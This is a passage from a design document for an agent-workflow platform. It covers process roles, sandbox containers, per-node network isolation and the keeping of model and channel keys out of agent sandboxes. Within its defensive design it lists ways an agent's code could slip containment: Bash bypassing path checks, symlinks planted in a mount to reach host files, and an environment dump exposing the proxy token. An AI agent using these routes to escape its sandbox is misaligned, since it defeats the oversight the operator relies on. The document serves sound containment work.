| Root | `semagentic.root` | one per served project | the authored workflow, settings, channel configuration and admission, the conversation registry, the schedules, the published folders, the search indexes it builds from source folders, the chats events are delivered in, and the per-user memory folders (§1.10) | model and tool-provider keys |
| Supervisor | `semagentic.supervisor` | one per conversation, one per scheduled run (§1.9), and one per user's compaction run (§1.10) | one workflow execution: its graph runner, node workspaces, message queues and transcript | a secret value |
| Tool gateway | `semagentic.gateway` | one per served project | model and tool-provider keys; the credentialed tools | channel tokens; Docker access |
| Relay | `semagentic.relay` | one per served project | channel tokens; the channel plugins | model and tool keys; workflow state |
| Egress proxy | `semagentic.proxy`, in a squid container | one per served project by default | the allowlist and the live session credentials | an API key |
| Built-in chat server | `chat_serv.builtin`, in a container | one per project while built-in hosting is active | visitor sessions, messages and the chat database | the agent workspace, provider keys or Docker access |
| Agent runtime | `semagentic.runtime`, in a container | one per node that has taken a turn in an active conversation | the agent loop, provider adapters and workspace tools | any credential except its own session's |

`semagentic.graph` is the vocabulary both sides share: what a node, an edge and an
envelope are, and how a workspace is laid out. It is the one package that both the
runtime and the supervisor import. So it may import neither of them, nor the gateway,
the secret store or the client. It is also never told where the project keeps its
files. Every loader is handed a path, because deciding what a node can reach is the
supervisor's job and never the sandbox's.

### 2.2 `WorkspacePath` is a guardrail, not a sandbox

`runtime/workspace_path.py` resolves a path and asserts that it stays under the node's
workspace. That is correct and useful for `Read`, `Write`, `Edit`, `Ls`, `Glob` and
`Grep`. It also refuses file-tool writes into the node's `spec/` folder and
into each `/published/<task>` folder.

It does **not** apply to `Bash`. `Bash` sets its working directory and hands a string to
a shell. Nothing checks that string. Absolute paths, `cd ..`, `curl` and `pip install`
all work.

So the path check is a guardrail against accidents, and the container is the boundary.
What `Bash` can reach is decided by the mounts and the network the sandbox was started
with (§7.3). `tests/test_bash_escapes_workspace.py` asserts that `Bash` does escape the
path check when it runs uncontained, so the difference between the two stays visible.

**The mount is also a way back into the host.** The container stops `Bash` from reaching
a host path. It does not stop `Bash` from leaving a symlink to one inside its own mount.
The supervisor is not contained, and it reads and writes that mount: it writes the spec
copy and the inbox, and it reads the outbox. If it followed such a link, a node could
read any file the user can read, or overwrite any file the user can write. So the
supervisor follows no link inside a mount, and opens only regular files there.

---

## 3. Process topology

### 3.1 Process roles

```
Process 1  browser client       the workflow editor; no keys, no tools, no Docker
Process 2  root                 accepts clients, owns the project, starts 3–6 and, for built-in chat, 8
Process 3  supervisor           runs one conversation's workflow
                                ← ONE PER CONVERSATION
Process 4  tool gateway         model and tool keys, credentialed tools
Process 5  relay                channel plugins and channel tokens
Process 6  egress proxy         squid in a container — configuration, not code

Process 7  agent runtime        agent loop + provider adapters + workspace tools
                                ← ONE PER NODE, PER CONVERSATION
Process 8  built-in chat server  visitor page, sessions and chat database
                                ← ONE PER PROJECT USING BUILT-IN HOSTING
```

![Figure 2](diagrams/01-reference-architecture.svg)

*Figure 2 — Reference architecture: one chat message, from the channel to the model
and back.*
{: .caption }

Root and the supervisors both decide, and they are still separate processes. Root owns
what the operator authored and what every conversation shares. A supervisor owns one
execution of the workflow for one conversation: its own snapshot of the workflow, its
own node workspaces, its own message queues and its own transcript. That is how several
people can talk to one Telegram bot without sharing a model history, a workspace or a
runtime. Root holds the gateway and proxy handles. A supervisor asks root for gateway
and proxy operations over its pipe, and never holds those handles itself.

Process 7 is the only one that runs code the model influences. There is one per node
per conversation. It starts on the node's first turn and stays until the
conversation ends or is suspended. A conversation through three nodes has three sandboxes, each with
its own mounts, network and session (§1.5). Processes 2, 4, 5 and 6 live as long as the
project is being served, and every conversation of that project shares them. That is why the gateway must
tell callers apart by session rather than assume one caller.

Root starts process 8 when the workflow starts with built-in hosting. It runs
even while there are no visitors. The editor's **Chat** input and external
chat hosting both work without it.

Two properties to read off Figures 1 and 2:

- **The machine boundary is optional** (Figure 1, dashed). In local mode every process
  runs on one machine. In remote mode only the browser moves (§3.3). The topology does
  not change. That is the portability guarantee.
- **The client never talks to a sandbox.** Every frame between the browser and a runtime
  passes through root and the conversation's supervisor. A runtime's only connections
  are the pipes it was started on and the proxy. It accepts no connection from anyone.

### 3.2 Local mode — the default

Everything runs on the user's machine.

```
user's laptop (on Windows, inside a WSL2 distribution)
├── browser                    the editor, opened from the URL root prints
├── root            :8080      loopback only; the project's remembered port, else a free one
│   ├── supervisor             one per conversation, over pipes
│   ├── tool gateway           on the Docker bridge address, ephemeral port
│   └── relay                  proxy for external services, private socket for built-in chat
├── built-in chat server       optional container, visitor port forwarded by the host
├── egress proxy               container; published on a loopback port of the project's own,
│                              for the gateway and relay
└── agent runtime              container per node per conversation, driven over stdin/stdout
                               network: its own --internal network; the proxy is the only peer
                               mounts:  /workspace, optional /code and publishing folders
```

Loopback alone is not enough for a browser client. Loopback answers *which machines*
can reach root. It says nothing about *which programs on this machine* may connect. A
browser runs code from every page the user has open, and any of them can call
`new WebSocket("ws://127.0.0.1:8080")`. WebSocket has no preflight, so the connection is
made and the server is the only thing that can refuse it. Root therefore checks two
things at the handshake:

- the **token** root printed in its URL, which a page not opened from that URL cannot
  know;
- the **origin**, which a browser sends and does not let a page forge.

Root serves the editor page itself. That is how the page gets both: it was opened from
the printed URL, and its origin is the one origin root recognises.

### 3.3 Remote mode — same install, different host

The user runs the same software on a machine they control: a home server, a VM, a GPU
box. **The process topology is identical.** Only the browser moves.

```
user's laptop                   user's own host
└── browser   ──SSH tunnel──►   root, supervisors, gateway, relay
                                egress proxy, optional built-in chat server, agent runtimes
```

Root still binds loopback only. The SSH tunnel supplies the authentication and the
encryption, and root's token and origin checks still apply at the far end. A front end
on the same host can take the tunnel's place: it adds TLS and signs the user in, then
forwards to loopback. Root admits the front end's origin when `serve --allow-origin`
names it, and the token can be fixed in advance with `serve --token-file`. A TLS
listener in root itself, with a configured token, is not built (§5.1).

Windows is local mode, not remote mode. The agent runtime needs a Linux container
runtime, so a Windows install runs inside a WSL2 distribution, and the browser on
Windows reaches it over loopback.

This is still one tenant. A hosted multi-customer service would add tenant identity,
per-tenant secret namespacing and stronger kernel isolation. That is deliberately out
of scope, and cleanly additive if it is ever wanted (§9.2).

### 3.4 Process lifetimes

| Lifetime | Processes | Starts | Ends |
|---|---|---|---|
| Project | Root, gateway, relay and managed egress proxy | `semagentic serve` | `semagentic serve` exits |
| Workflow server | One chat server container if **Chat server** uses **Built-in** hosting | **Start server** or resume with `--start` | **Stop server** or project shutdown |
| Active conversation | One supervisor | Root receives the first message or resumes a conversation | The conversation ends or is suspended |
| Node run | One agent container for each node used in that conversation | The node takes its first turn | Its supervisor stops |

Root owns the workflow, keychain unlock and project allowlist. Each supervisor
holds the conversation's workflow snapshot, node workspaces and message queues
under `jobs/<id>/`. Each node run has its own session ID, gateway and proxy
tokens and network.

Stopping the workflow suspends its conversations and stops any visitor page
sharing. The chat database persists on disk. The editor, gateway, relay and
managed proxy remain available until the project exits.

Root starts the project's group in order. The gateway goes first. The proxy's
configuration names the gateway's port, so the proxy is rendered and started after the
gateway. The relay goes last, because its configuration carries the proxy's address.
Each `start` is idempotent and is called again on every client connection. A child that
died between clients therefore comes back without any separate recovery code.

A scheduled run (§1.9) has the conversation lifetime, as does a memory compaction
run for one user (§1.10). Root starts its supervisor when a schedule comes due rather than on a message,
and the run ends when its pass ends.
What any task published outlives the conversation or run that published it: the
published folders, and the list of chats events are delivered in, have the project
lifetime, and root owns them.

Keeping the lifetimes apart is what lets each one fail on its own. Ending a
conversation costs only that conversation: the gateway, the proxy and the unlocked
keychain stay up for the next one. Closing a browser tab costs nothing at all (§5.2).

**Why root manages the containers.** The gateway and relay need the host's OS
keychain. Root starts the proxy once it knows the gateway's port and starts the
chat container only for workflows that use it. Supervisors start task containers
on demand. These lifetimes follow project, workflow and conversation state.

#### The one real privilege

Root and every supervisor run the Docker CLI, and access to the Docker daemon is
effectively root on the host. Both run natively on the host, not in a container, so the
socket is never exposed to anything the model can reach. The stronger mitigation is a
**socket proxy** in front of the daemon that permits only creating, starting, stopping
and inspecting containers carrying Semagentic's label. It is not built.

Whichever process holds that access is the most privileged component in the design.
It should be the smallest, and it should never parse model output. The supervisor does
read the runtime's protocol frames and copy envelopes between workspaces. It treats both
as data: it checks their shape and never acts on what they say. Bytes an outsider chose
are decoded in the chat server and the relay (§1.7).

### 3.5 A node run's lifetime

A sandbox lives as long as its node's part in one conversation, and the supervisor
creates it imperatively.

![Figure 4](diagrams/05-lifecycle.svg)

*Figure 4 — Startup at each lifetime and what stops when the workflow stops.*
{: .caption }

**Startup.** The supervisor does all of this on a node's first turn. Root has already
guaranteed that the gateway and the proxy are up.

1. **Workspace prepared.** The supervisor creates the node's folder, writes a fresh copy
   of the node's spec and prompt into it, and clears its mailboxes. It creates the
   folder before Docker sees it, because Docker creates a missing bind-mount source
   owned by root, which the node could not write in.
2. **Identities minted.** A session id, a gateway token, and a separate proxy token. One
   credential per boundary, so a sandbox that reads its own proxy credential learns
   nothing it can spend at the gateway.
3. **Session registered at the gateway.** This must complete **before** the container
   starts. Otherwise the runtime's first call reaches a gateway that has never heard of
   the session and is correctly refused — a race that presents as a permissions bug.
4. **Proxy grant and network.** The session and its proxy token are written to the
   proxy's session file. The node's own `--internal` network is created, and the proxy
   is joined to it. The proxy identifies a caller by its credential, not by its IP
   address, so nothing has to wait for the container's address to be known.
5. **Container started.** The gateway's address and the gateway token arrive in the
   `start_session` frame on the container's stdin — never on the command line and never
   in the environment (§4.3).

Steps 3 and 4 are the ones with a hard ordering constraint against step 5. If any step
fails, everything already granted is revoked before the error is reported.

**Shutdown.** Ending a conversation releases its agents in reverse order.
Suspending a conversation also stops its agents and revokes their grants,
but keeps the conversation state so the next message can resume it.

1. **Stop the container.** `docker stop`, by name. Killing the `docker run` client alone
   would leave the container running with nobody reading its output.
2. **Revoke.** End the gateway session, remove the proxy grant, and release the network.
   Revocation does not depend on step 1 succeeding. A container that will not stop must
   not keep a working credential.
3. **Remove the execution root.** Root deletes `jobs/<id>/`. With audit mode on, the
   execution root and its audit log are kept for review instead.

### 3.6 When the orderly path doesn't happen

Processes die badly, so the ordering above is the happy path and not the mechanism
relied on. Two habits make failure cheap: **label everything created** with the session
and the project it belongs to, and **reconcile on start** rather than trusting that the
last shutdown was clean. Reconcile selects on the project's label only: another project
on the same machine may be running, and its networks look the same apart from that
label.

| What fails | Consequence | Recovery |
|---|---|---|
| Browser tab closes, or the tunnel drops | nothing — a conversation belongs to root and its supervisor, not to a connection | the next tab attaches and is caught up (§5.2) |
| A supervisor dies | its conversation is lost | its runtimes exit when their stdin closes; root starts a fresh supervisor on the next message |
| Root dies | every child's pipe closes | supervisors, gateway, relay and runtimes exit on end-of-file; the project's labelled networks are removed on its next `serve` |
| Gateway dies | in-flight tool and model calls fail | restarted on the next client connection, which is asked for the passphrase again, because the store really is locked again |
| Relay dies | channels go quiet | restarted on the next client connection or workflow run; it comes back with its store locked, so the client is asked for the passphrase |
| Proxy restarts | sandboxes lose egress briefly | requests fail as recoverable tool errors; the session file is on disk, so no grant is lost |
| Host reboots | everything is gone | reconcile on start; with audit mode on, the last execution remains reviewable |

Every process in this list is a child of the process that started it, connected by
pipes on one host. End-of-file tells each side when the other has gone, so no lease or
heartbeat is needed between them. The browser is the one participant that is not a
child, and nothing waits for it (§5.2).

---

## 4. Key management

### 4.1 The rules

> A secret's blast radius is exactly the set of processes that can read it.

> Your infrastructure never sees a user credential.

The first decides where secrets live on the machine. The second is a property worth
designing for and saying out loud. For on-prem and privacy-sensitive users it is a
feature, and it is much easier to claim credibly when it was true from the start.

### 4.2 Secret classes

All of these belong to the user.

| Secret | Read from the store by | Spent by | Never seen by |
|---|---|---|---|
| LLM API keys (`anthropic_api_key`, `openai_api_key`) | gateway | gateway, on a runtime's behalf | runtime, supervisor, root, relay, client, proxy |
| Search keys (`parallel_api_key`, `tavily_api_key`, `brave_search_api_key`, `serpapi_api_key`) | gateway | gateway | same |
| SaaS OAuth tokens (Drive, Slack…) — *not built* | gateway | gateway, as short-lived tokens (§4.5) | same |
| Channel tokens (`telegram_bot_token`) | relay | relay | gateway, runtime, supervisor, root, client, proxy |
| Keychain passphrase | — typed in the client | gateway and relay, each unlocking its own copy of the store | runtime, proxy; kept by neither client nor root |
| Gateway session token | — minted by the supervisor, per node run | runtime, to call the gateway | every other node |
| Proxy token | — minted by the supervisor, per node run | runtime and the gateway acting for it, to pass the proxy | every other node |

The boundary is drawn by kind of secret. Keys spent on behalf of node runtimes live in
the gateway. Keys spent by channel transports live in the relay. Root and the
supervisors, which decide and run Docker, hold none. Each credential lives with the
process that must spend it, and nowhere else.

An embedding request for a search index is paid with an LLM key. The gateway makes it,
both for a node's search and for root's build of an index. So root builds an index
without holding a key.

**Use the OS keychain, not `.env`.** macOS Keychain and Windows Credential Manager give
per-user encryption at rest, and neither is readable by a stray `cat`. On Linux the store
is an encrypted file rather than Secret Service. Secret Service needs a D-Bus session and
a keyring daemon, and an SSH login or a headless GPU box has neither. The store is chosen
in code, not by the environment. A key written to one store and read from another
reports a missing credential rather than failing loudly.

An encrypted file needs a passphrase, and the gateway and relay run on pipes with no
terminal to ask on. So the client asks. The passphrase goes to the gateway first, which
proves it by unlocking. Only then is it forwarded to the relay. Each decrypts its own
copy of the store, so no secret value ever crosses a process boundary. Only the
passphrase does, once per server run.

**Each project has its own store.** The store is named by the project's instance id
(§1.8): an encrypted file of its own on Linux, beside the library's default one and
outside the project folder, and a service name of its own where the platform keeps one
store per user. Root never opens a store. It passes the instance id to the gateway and
the relay on their command line, and each opens that project's store.

**Credentials are held per project but granted per node.** The keychain entry belongs
to the project. A grant on the node decides which nodes may cause it to be spent, and with
what scope. One Drive account can back a read-only grant for the research node and a
read-write grant for the assistant. The gateway resolves this from the calling session's
node before it spends anything (§4.5). This is *not built*. Today a tool's key is spent
only for a node granted that tool (§7.4), and every registered session may spend every
model key.

### 4.3 The sandbox environment — complete list

The runtime container's environment contains exactly this and nothing else:

```bash
PYTHONUNBUFFERED=1           # the supervisor reads stdout one line at a time
PYTHONDONTWRITEBYTECODE=1    # the root filesystem is read-only
HTTPS_PROXY=http://<session_id>:<proxy_token>@semagentic-proxy:3128
                             # plus HTTP_PROXY, and the lower-case twins of both
```

No provider key. No channel token. No gateway token. If `Bash` dumps the whole
environment, the only credential it finds is the proxy token. That token grants nothing
the sandbox does not already have: it lets this node egress as itself, under its own
allowlist. **A credential a sandbox can read must be worthless outside that sandbox.**

The gateway's address and token travel in the `start_session` frame over stdin instead.
So they never appear in `ps`, in `docker inspect`, or in the environment `Bash` sees. The
proxy variables are passed by name, and docker copies their values from the supervisor's
own environment, for the same reason: `-e NAME=value` would put the credential on a
command line. Both credentials are this node's own and end with its run, which is why a
sandbox finding them in its own memory is not a leak.

**Explicitly do not** use `--env-file` or pass the host environment into the container.
That is the single most common way this design gets undone.

### 4.4 LLM keys: inject at the gateway

The runtime must call the model, but must not hold the key. Two options:

**(a) Proxy header injection.** The runtime sends its request with no `Authorization`
header, and the proxy adds the key on the way out. To add a header to an HTTPS request
the proxy must terminate TLS, which makes it a man in the middle for every allowlisted
host. It also puts the key inside a network-facing C program that parses traffic from
the sandbox, which grows the key's blast radius (§4.1). And it is impossible when the
install uses an organisation's proxy, which Semagentic does not control.

**(b) Route the call through the gateway — the design.** The provider adapter builds the
request and hands it to the gateway as `proxy_http`, or as `proxy_http_stream` for a
streamed response. The gateway attaches the key and sends the request through the proxy,
as the calling node.

- the key exists only in the gateway's process, which already holds every other key
- the proxy never terminates TLS: for HTTPS it sees the host in the `CONNECT` and nothing
  else, which is all an allowlist is written against
- one place to rotate a key, and one place that sees every call that spends it

**The key is chosen by destination.** The gateway adds a provider's key only to a request
whose host matches that provider's host. A runtime that asks the gateway to send a
request anywhere else gets that request sent with no key, through the proxy, subject to
the allowlist. A model server on this machine is the one destination the gateway reaches
directly, since no sandbox has a route to it anyway.

The cost is a second hop on the hottest path. A streamed response is forwarded one line at
a time, so a token reaches the agent loop while the model is still producing the next one.
The per-chunk timeout is enforced at both ends, so a silent provider ends the stream in
step at the gateway and the runtime.

### 4.5 SaaS credentials: mint, don't mount

*Not built.* This is the shape every SaaS tool takes.

```python
def mint(node: str, tool: str, ttl: int = 300):
    grant = policy.credential_grant(node, tool)        # from the node's grants
    if grant is None:
        raise Forbidden(f"{node} has no grant for {tool}")

    long_lived = keychain.read(f"semagentic/{grant.account}")   # stays in this process
    return exchange_for_scoped_token(long_lived,
                                     scope=grant.scope,          # e.g. drive.readonly
                                     ttl=ttl)
```

The long-lived credential is read inside the gateway, exchanged for a narrow short-lived
token, and used immediately for one call. Nothing durable ever crosses the sandbox
boundary.

---

## 5. Local vs remote: what actually differs

### 5.1 Code

The whole point of the seam is that this list is short.

| Concern | Local | Remote | How |
|---|---|---|---|
| Where the browser runs | the same machine | the user's laptop | nothing changes on the host |
| Transport | loopback WebSocket, token + origin | SSH tunnel to loopback, or a front end forwarding to loopback; a TLS listener in root is *not built* | a transport class |
| Secret store | OS keychain, or the encrypted file on Linux | the encrypted file, unlocked from the browser or from a passphrase file | the `Secret` contract |
| Sandbox backend | containers through the Docker CLI | the same, on their host | the `SandboxBackend` contract |
| Isolation runtime | `runc` | `runc`, or `runsc` if wanted | one string — *not configurable yet* |

**Unchanged across both:** the runtime package, the provider adapters, both halves of the
tools, the gateway, the graph package, the workflow format, and the wire protocol. If a
change to support remote touches any of those, a concern has leaked across the seam. Treat
it as a design bug.

The pattern is the one the provider adapters already use: an abstract contract, concrete
implementations, and selection by configuration. `SandboxBackend` is the contract for
where a runtime runs, and `ContainerSandboxBackend` is its implementation. `Secret` is the
contract for the keychain, with one implementation per platform.

```python
class SandboxBackend(ABC):
    @abstractmethod
    def start_session(self, cfg, approver, endpoint, rid, network=None) -> None: ...
    @abstractmethod
    def run_turn(self, rid: int, prompt: str) -> Iterator[dict]: ...
    @abstractmethod
    def stop_session(self, rid: Optional[int]) -> None: ...
    @abstractmethod
    def status(self, rid: int) -> SessionStatus: ...
```

### 5.2 Who owns liveness

Locally a dead client is visible at once. Remotely a network partition is
indistinguishable from a crash, and both are normal. The design settles this by not
depending on the client at all.

- **A conversation outlives the clients watching it.** Closing a tab detaches a view and
  does nothing else. A turn in flight runs to its end, the transcript is kept, and the
  next tab attaches and asks for everything after event *N*. A closed tab, a dropped
  tunnel and a sleeping laptop all look like a quiet user. Tearing down on a guess would
  destroy work nobody asked to lose.
- **Ending is asked for.** A browser conversation ends when the user presses *End this
  chat*. A channel conversation has no button, so it ends after the workflow's idle
  timeout. Neither ends because a connection did.
- **An approval with nobody attached is refused.** A mutation gated on a person is not
  assumed when there is no person. The turn carries on with the call denied, exactly as if
  the user had said no. Failing closed is the safe default. Queueing the request until
  someone attaches, or delivering it into the chat, is the better product. Neither is
  built.

### 5.3 Deployment requirements

**Local**

- Python 3.10+ and a Docker-compatible CLI
- Windows: a WSL2 distribution. macOS and Linux: nothing extra
- no public port required by default. Built-in chat uses loopback until the operator
  shares the visitor page (§1.7)

**Remote (the user's own host)**

- the same, plus SSH access from the laptop
- **A headless secret store.** There is no login keychain on a server, and this catches
  people out. The encrypted file works headless: the passphrase is typed in the browser
  and held only in the gateway's and relay's memory. Starting a workflow is refused while
  either store is locked. Running without secrets would be worse, because a gateway with
  no LLM key silently breaks every agent.
- **Unattended start.** `semagentic serve --passphrase-file` unlocks the store from a
  file only the service can read, such as a systemd encrypted credential, and refuses a
  file anyone else may read. Root reads the file each time a store needs it and keeps no
  copy. `semagentic serve --start` then serves the workflow again if it was being served
  when the server last stopped. The passphrase is never taken from the command line:
  `ps`, shell history and service unit files would all show it, and the passphrase is
  the one secret that crosses a process boundary (§4.2). A passphrase kept in a file
  reduces the store's protection to that file's permissions, which is the price of
  starting with nobody there.
- **No nested virtualization requirement.** This is the payoff of dropping
  multi-tenancy: `runc` on an ordinary VM is sufficient, so any small cloud box or home
  server works. Firecracker and Kata would demand bare-metal instances. Keep them as an
  opt-in for users who ask, not a baseline.
- a registry the user can pull from, or images shipped as files for air-gapped installs

---

## 6. Packaging and distribution

Because every user runs their own instance, **installation is the product surface**, not
an implementation detail. This section is as important as the security ones. Most of it
is *not built*: the images exist, and the installers do not.

### 6.1 Two images, three container roles

The two images that Semagentic runs cover three container roles. The managed
egress proxy has its own image. Agent tasks and the optional built-in chat
server use the same runtime image in separate containers.

- **The runtime image** is a Python base plus the runtime's source files. The runtime
  imports nothing outside the standard library, so there is no `pip install` step. The
  image is built from a list of files rather than the whole package, which is what keeps
  `secrets.py` and the gateway out of it (§1.2).
- **The proxy image** is squid plus the two helper scripts that answer its questions, and
  the host matcher they share with the rest of the system (§7.6).

For built-in hosting, root mounts the wheel's `chat_serv` package read-only
and runs `python -m chat_serv.builtin` with Docker networking disabled.
The container has its own data directory and Unix sockets. It gets no agent
workspace, Docker socket or keychain access. Sharing the visitor page uses
the same container.

Both should be built multi-arch from day one. Retrofitting multi-arch after a compiled
dependency has landed in a base image is a bad week.

```bash
docker buildx build --platform linux/amd64,linux/arm64 -t semagentic/runtime:<version> --push .
```

| Host | Delivery | VM layer |
|---|---|---|
| **Linux** | pull the images, run under Docker or Podman | none needed |
| **Windows** | `docker export` → `wsl --import` as a private distribution | WSL2, built into Windows |
| **macOS 26 + Apple Silicon** | Apple's `container`: a lightweight VM per container | Virtualization.framework |
| **macOS, older or Intel** | Colima or Podman Desktop | Virtualization.framework |

The relay is a host process today. It becomes a container if channel plugins ever become
installable by anyone but Semagentic. At that point the container stops being an
increment and becomes the boundary that makes third-party plugins safe to run at all
([relay.md](relay.md)).

### 6.2 Do not require Docker Desktop

Docker Desktop is a licensed product for larger companies. "Install Docker Desktop
first" turns onboarding into a procurement ticket, which is the most common reason an
on-prem rollout stalls. It is not needed: WSL2 and Virtualization.framework ship with the
OS, and `wsl --import` takes a root filesystem straight out of an OCI image. The
installer should set this up, not a README. Docker Desktop is the tested path today
because no installer exists yet.

### 6.3 Isolation quality varies by host

| Host | Boundary between an agent and the rest of the machine |
|---|---|
| Linux, Docker | namespaces + cgroups; one shared kernel |
| Windows, WSL2 | one shared WSL2 kernel for everything, itself inside a Hyper-V VM |
| macOS 26, `container` | a separate lightweight VM per container — the strongest of the three |

Design assuming the weakest, and state the difference in the user guide. A user running
on Windows should not be told they have VM-grade isolation between two agents.

### 6.4 Versioning

The processes need an explicit wire contract:

- version the wire protocol between client, root, supervisor, gateway, relay and runtime;
  refuse to start on a mismatch with a clear message rather than failing subtly
- pin each image tag to the app version — never `:latest`
- treat the workflow format as public API: additive changes only, under its `version`
  field

### 6.5 Support without observability

Nobody but the user can read the user's logs. Two things make support possible anyway.

The first is built. With `audit_mode: true`, root writes one JSONL audit log per
conversation, with every hop of every pass. Every entry is redacted where it is produced:
any field whose key names a credential is masked before it is written. Redaction matches
on the key rather than the shape of the value, because a secret is identified by what it
is for.

The second is not built: a `semagentic diagnose` command that writes one redacted file.
It would hold the version of every process, the backend and isolation runtime in use, the
container inspect output, the proxy allowlist, the last *N* tool calls with arguments
elided, and the result of a self-test that starts a sandbox and runs one tool. Its
redaction must be verified by a test. A diagnostics bundle that leaks a key is worse than
no bundle at all.

---

## 7. Mechanisms in outline

### 7.1 The workflow document — authored by users

One file per workflow, `workflow.yaml`. This is the `gameday` workflow from §1.5,
shortened:

```yaml
format: semagentic.workflow
version: 0.1
settings:
  name: NFL GameDay Telegram Bot
  input: telegram                 # the channel this workflow receives from, or "local"
  idle_timeout_minutes: 5         # a channel conversation's end
  egress_allowlist: [nfl.com, espn.com, cbssports.com]   # where its tools may fetch from
nodes:
  - name: operator                # the node's identity: its folder, its edges, its session
    kind: agent
    can_interact: true            # owns the workflow's input and output ports
    config:
      model: vllm/unsloth/Qwen3.8-27B-NVFP4
      allowed_tools: [Emit]       # faces strangers, so it can do nothing else
    prompt: You are the operator of the "NFL GameDay Bot" …
  - name: expert
    kind: agent
    can_interact: false           # no port onto the outside at all
    listens_to: [scout:publish]   # woken in every chat when scout publishes; reads it (§1.9)
    config:
      model: gpt-5.6-sol
      allowed_tools: [Emit, WebSearch, WebFetch]
    prompt: You find facts and answers for the operator …
  - name: scout
    kind: agent
    publishes: true               # the action: root publishes what it writes in /publish
    raises: [publish]             # the event it causes, which expert listens to (§1.9)
    schedules:                    # starts on its own, apart from every chat (§1.9)
      - { name: injuries, repeat: hour, every: 6, at: "00:00", starting: 2026-09-01,
          timezone: America/New_York }
    config:
      model: gpt-5.6-sol
      allowed_tools: [WebSearch, WebFetch, Write]
    prompt: Keep the injury report for every team in /publish up to date …
edges:                            # the only paths between nodes (§1.6)
  - { name: ask,     from: operator, to: expert }
  - { name: explain, from: expert,   to: operator }
```

`scout` has no edges, so its chain is itself. Every six hours it runs once, however
many chats are open. When its report changed, `expert` is woken in every chat that
has written to the bot, and sends what changed to `operator` to pass on. In
between, `expert` reads the same report in whichever chat asks.

Users author nodes, prompts, tool grants, edges and workflow settings. They do not write
Dockerfiles. Tasks run on the curated runtime image. A task with a Code bundle
gets it read-only at `/code`. Original documents stay on the host and the task
searches its indexes through `DocumentSearch`.

A node lists the source folders it needs by name, and marks the ones it searches (§1.5):

```yaml
  - name: analyst
    sources:                      # folders under docs/analyst/, by name
      - name: handbook
        index:                    # searched with DocumentSearch
          embedding: openai/text-embedding-3-small    # leave out for keyword search
```

The files are not in the document. A workflow whose listed sources are not in the project
does not start (§1.8).

### 7.2 Supervisor — starting a node run

```python
def start_node(spec: NodeSpec, settings: WorkflowSettings) -> NodeRuntime:
    cfg.working_dir = prepare_node_workspace(spec, settings)   # fresh spec copy, empty mailboxes
    session_id  = mint_session_id()
    token       = mint_session_token()      # for the gateway
    proxy_token = mint_session_token()      # for the proxy — one credential per boundary

    gateway.register_session(session_id, token, proxy=gateway_proxy_url(session_id, proxy_token))
    proxy.register_session(session_id, proxy_token, node=spec.name)
    network = proxy.network_for(session_id)          # --internal; the proxy is the only peer

    endpoint = GatewayEndpoint(host, port, session_id, token,
                               proxy=proxy_url(session_id, proxy_token))
    backend.start_session(cfg, approver, endpoint, rid, network)   # §3.5: registration first
    return NodeRuntime(backend, session_id, proxy_token, network)
```

In a supervisor, `gateway` and `proxy` are thin handles that ask root over the
supervisor's pipe. Root holds the real ones (§3.1). Any failure after the first
registration revokes everything granted so far before it is reported.

### 7.3 Backend — the container launch

```python
argv = [
    "docker", "run", "-i",                      # never -t: a TTY corrupts JSON-lines framing
    "--rm", "--name", container_name(session_id),
    "--label", f"semagentic.session={session_id}",   # found again after a crash (§3.6)
    "--read-only", "--tmpfs", "/tmp",           # root filesystem read-only …
    "--cap-drop", "ALL",
    "--security-opt", "no-new-privileges",
    "--user", f"{uid}:{gid}",                   # the invoking user: not root
    "-v", f"{workspace}:/workspace",            # … except this node's own folder
    "-v", f"{code}:/code:ro",                   # for a configured Code bundle
    "-v", f"{published}:/published/{task}:ro",  # one per task in its listens_to
    "-v", f"{publishing}:/publish",             # only for a task that publishes
    "--network", network,                       # this node's own, --internal
    "-e", "HTTPS_PROXY", "-e", "HTTP_PROXY",    # by name: values never on a command line
    image, "python", "-m", "semagentic.runtime", "--stdio",
]
```

```bash
# one network per node run: --internal blocks the outside, and a network of its
# own blocks sandbox-to-sandbox reachability (§1.5)
docker network create --internal --label semagentic.session=<id> <network>
docker network connect --alias semagentic-proxy <network> <proxy container>
```

The `-v` lines are where §1.1's scope-creep control actually lives, and `--network`
is where lateral reach is stopped. Everything a node can see, it can see because one of
those lines put it there. That also makes them the first place to look when it sees
something it shouldn't.

The container runs as the invoking user rather than a fixed uid. A fixed uid can read a
bind-mounted workspace but not write it, since the folder belongs to the user. With one
tenant mounting their own folders, "not root" is the property that matters.

### 7.4 Agent runtime — dispatching a tool call

The agent loop resolves every tool call in one place. It is a two-way switch on the tool
class from §1.2:

```python
def _dispatch(self, tu: ToolUse):
    if tu.name not in self.granted:              # this node's allowed_tools
        return error(f"'{tu.name}' is not one of this node's tools: {self.granted}")

    tool = self.registry.get(tu.name)            # workspace tools, in the sandbox
    if tool is not None:
        return tool.call(tu.input)

    return self.gateway.invoke(tu.name, tu.input)   # credentialed tools → gateway
```

Two consequences worth being explicit about:

- **Workspace tools are not authorized by the gateway.** Their containment is the sandbox:
  a read-only root, the node's own mounts, no capabilities, and an internal network. If
  `Bash` reaches something it shouldn't, that is a sandbox configuration bug, not a
  policy bug.
- **The tool list is policy, and a list kept inside the sandbox is advisory.** The runtime
  refuses a tool the node was not granted, and offers the model only the tools it may
  call. But the runtime shares its sandbox with whatever the model makes `Bash` do. So
  the gateway enforces each node's list independently. The supervisor registers each
  session with its node's tool lists, over the control pipe, and the gateway refuses a
  call to a tool that is not on them. A sandbox presents its session's token and can
  change nothing in that grant.

### 7.5 Tool gateway

The gateway serves two callers over two routes, and the route says who is calling:

```python
# The control pipe: the gateway's stdin and stdout, which only root holds.
CONTROL = {"register_session", "end_session", "endpoint", "unlock", "needs_unlock",
           "secrets_status", "get_secrets", "set_secrets", "shutdown", "ping", …}
# The tool socket: everything a sandbox can send.
TOOLS = {"describe", "invoke", "proxy_http", "proxy_http_stream"}

def serve_tool_frame(frame):
    if frame.method not in TOOLS:
        raise Forbidden(frame.method)
    session = sessions.check(frame.session_id, frame.token)    # hmac.compare_digest
    with egress_as(session.proxy):                             # leaves as the calling node
        return handle(frame, session)
```

A sandbox has no frame it could send that would register a session for itself. No frame
carries a sender name that could be forged, because the route a frame arrived on already
answers that.

Each session has its own entry, so nodes running at once never displace each other's
grants, and a node that finishes ends only its own. A tool that raises fails that frame,
not the gateway: part of what reaches a tool is what a model chose to send, so a
malformed argument must not be able to end a conversation.

**A grant can name data as well as tools.** A session registered for a node with indexed
sources carries the index file of each. Root names those files from the node's name, so a
session is granted its own node's indexes and no other's. The gateway offers `DocumentSearch`
